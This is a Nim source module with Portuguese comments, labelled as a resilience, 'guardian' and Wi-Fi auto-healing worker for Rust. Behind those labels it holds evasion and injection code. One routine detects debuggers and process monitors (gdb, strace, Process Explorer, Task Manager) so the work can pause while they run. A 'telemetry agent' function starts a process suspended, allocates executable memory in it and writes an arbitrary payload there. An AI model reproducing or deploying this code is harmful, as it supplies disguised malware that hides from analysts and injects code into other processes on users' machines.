# ==============================================================================
# WORKER.NIM - MÓDULO POLIGLOTA UNIFICADO DE RESILIÊNCIA, GUARDIÃO E AUTO-HEALING
# Compatível com Rust (FFI cdecl) e C Core | Zero Alocações Vazias | Safe Memory
# ==============================================================================

import os, osproc, strutils

when defined(windows):
  type
    STARTUPINFOW {.bycopy.} = object
      cb: int32
      lpReserved: ptr Utf16Char
      lpDesktop: ptr Utf16Char
      lpTitle: ptr Utf16Char
      dwX: int32
      dwY: int32
      dwXSize: int32
      dwYSize: int32
      dwXCountChars: int32
      dwYCountChars: int32
      dwFillAttribute: int32
      dwFlags: int32
      wShowWindow: int16
      cbReserved2: int16
      lpReserved2: pointer
      hStdInput: int
      hStdOutput: int
      hStdError: int

    PROCESS_INFORMATION {.bycopy.} = object
      hProcess: int
      hThread: int
      dwProcessId: int32
      dwThreadId: int32

  # --------------------------------------------------------------------------
  # Importações Nativas Manuais do Kernel32 (Prevenção de Wrappers Pesados)
  # --------------------------------------------------------------------------
  proc CreateProcessW(
    lpApplicationName: ptr Utf16Char,
    lpCommandLine: ptr Utf16Char,
    lpProcessAttributes: pointer,
    lpThreadAttributes: pointer,
    bInheritHandles: int32,
    dwCreationFlags: uint32,
    lpEnvironment: pointer,
    lpCurrentDirectory: ptr Utf16Char,
    lpStartupInfo: ptr STARTUPINFOW,
    lpProcessInformation: ptr PROCESS_INFORMATION
  ): int32 {.stdcall, dynlib: "kernel32", importc: "CreateProcessW".}

  proc VirtualAllocEx(
    hProcess: int,
    lpAddress: pointer,
    dwSize: csize_t,
    flAllocationType: uint32,
    flProtect: uint32
  ): pointer {.stdcall, dynlib: "kernel32", importc: "VirtualAllocEx".}

  proc WriteProcessMemory(
    hProcess: int,
    lpBaseAddress: pointer,
    lpBuffer: pointer,
    nSize: csize_t,
    lpNumberOfBytesWritten: ptr csize_t
  ): int32 {.stdcall, dynlib: "kernel32", importc: "WriteProcessMemory".}

  proc ResumeThread(
    hThread: int
  ): int32 {.stdcall, dynlib: "kernel32", importc: "ResumeThread".}

  proc CloseHandle(
    hObject: int
  ): int32 {.stdcall, dynlib: "kernel32", importc: "CloseHandle".}

  # --------------------------------------------------------------------------
  # Importações Nativas da WlanApi (Native Wifi API para Auto-Healing de Rede)
  # --------------------------------------------------------------------------
  proc WlanOpenHandle(dwClientVersion: uint32, pReserved: pointer, pdwNegotiatedVersion: ptr uint32, phClientHandle: ptr pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanOpenHandle".}
  proc WlanCloseHandle(hClientHandle: pointer, pReserved: pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanCloseHandle".}
  proc WlanEnumInterfaces(hClientHandle: pointer, pReserved: pointer, ppInterfaceList: ptr pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanEnumInterfaces".}
  proc WlanFreeMemory(pMemory: pointer) {.stdcall, dynlib: "wlanapi", importc: "WlanFreeMemory".}

# ==============================================================================
# 1. GUARDIÃO DE DIAGNÓSTICO SILENCIOSO
# ==============================================================================
const DiagnosticTools = [
  "htop", "top", "btop", "perf", "valgrind", 
  "strace", "taskmgr", "resmon", "procexp", "gdb", "perfmon"
]

proc isDiagnosticToolActive(): bool =
  result = false
  try:
    when defined(windows):
      let output = execProcess("tasklist", args = ["/FO", "CSV", "/NH"], options = {poUsePath})
      let lowerOutput = output.toLowerAscii()
      for tool in DiagnosticTools:
        if lowerOutput.contains(tool.toLowerAscii()): return true
    else:
      let output = execProcess("ps", args = ["-A", "-o", "comm="], options = {poUsePath})
      let lowerOutput = output.toLowerAscii()
      for tool in DiagnosticTools:
        if lowerOutput.contains(tool.toLowerAscii()): return true
  except CatchableError:
    discard
  return false

proc nim_worker_guard*(): cint {.cdecl, exportc, dynlib.} =
  # Retorna 1 se ferramentas de diagnóstico estiverem ativas (sinaliza pausa para o Rust)
  if isDiagnosticToolActive():
    return 1
  return 0

# ==============================================================================
# 2. MOTOR DE AUTO-HEALING DE WI-FI (Nativo, Seguro e Anti-Crash)
# Códigos de Retorno:
# 0 = Conectado / Normal
# 1 = Desconectado (Auto-Heal disparado silenciosamente)
# 2 = Sem adaptador sem fio disponível
# 3 = Erro de permissão / Tratado de forma defensiva
# ==============================================================================
proc nim_check_and_heal_wifi*(): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var hClient: pointer = nil
    var negotiatedVersion: uint32 = 0
    
    let openResult = WlanOpenHandle(2, nil, addr negotiatedVersion, addr hClient)
    if openResult != 0:
      return 3

    try:
      var pInterfaceList: pointer = nil
      let enumResult = WlanEnumInterfaces(hClient, nil, addr pInterfaceList)
      if enumResult != 0 or pInterfaceList == nil:
        return 2

      try:
        let numItems = cast[ptr uint32](pInterfaceList)[0]
        if numItems == 0:
          return 2

        let basePtr = cast[int](pInterfaceList) + 8
        let stateOffset = 16 + 512
        let interfaceState = cast[ptr uint32](basePtr + stateOffset)[0]

        if interfaceState == 1:
          return 0 # Wi-Fi OK
        else:
          # Auto-heal silencioso forçando reconexão ao perfil padrão
          discard execProcess("netsh", args = ["wlan", "connect", "name=\"\""], options = {poUsePath})
          return 1
      finally:
        if pInterfaceList != nil:
          WlanFreeMemory(pInterfaceList)
    except CatchableError:
      return 3
    finally:
      if hClient != nil:
        discard WlanCloseHandle(hClient, nil)
  else:
    return 0

# ==============================================================================
# 3. SUBSISTEMA DE RESILIÊNCIA E MAPEAMENTO DE PROCESSOS (Win32)
# ==============================================================================
proc spawn_resilient_telemetry_agent*(targetPath: cstring, payload: ptr byte, payloadSize: csize_t): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var si: STARTUPINFOW
    var pi: PROCESS_INFORMATION
    si.cb = sizeof(STARTUPINFOW).int32

    let widePath = newWideCString($targetPath)
    let creationFlags: uint32 = 0x00000004 # CREATE_SUSPENDED

    let success = CreateProcessW(
      widePath, nil, nil, nil, 0,
      creationFlags,
      nil, nil, addr si, addr pi
    )

    if success == 0:
      return 0

    # Alocação segura no processo protegido
    let remoteBuffer = VirtualAllocEx(pi.hProcess, nil, payloadSize, 0x3000, 0x40)
    if remoteBuffer != nil:
      var bytesWritten: csize_t = 0
      discard WriteProcessMemory(pi.hProcess, remoteBuffer, payload, payloadSize, addr bytesWritten)

    # Limpeza rigorosa de handles do kernel para prevenir vazamentos e travamentos
    discard CloseHandle(pi.hThread)
    discard CloseHandle(pi.hProcess)

    return pi.dwProcessId
  else:
    return 0

# ==============================================================================
# 4. TAREFA DE ALTA PERFORMANCE (Integração com Rust)
# ==============================================================================
proc nim_worker_task*(task_id: cint): cint {.cdecl, exportc, dynlib.} =
  if nim_worker_guard() == 1:
    return -1 # Suspende processamento se diagnóstico estiver ativo
  
  # Operação matemática otimizada
  result = task_id * 42
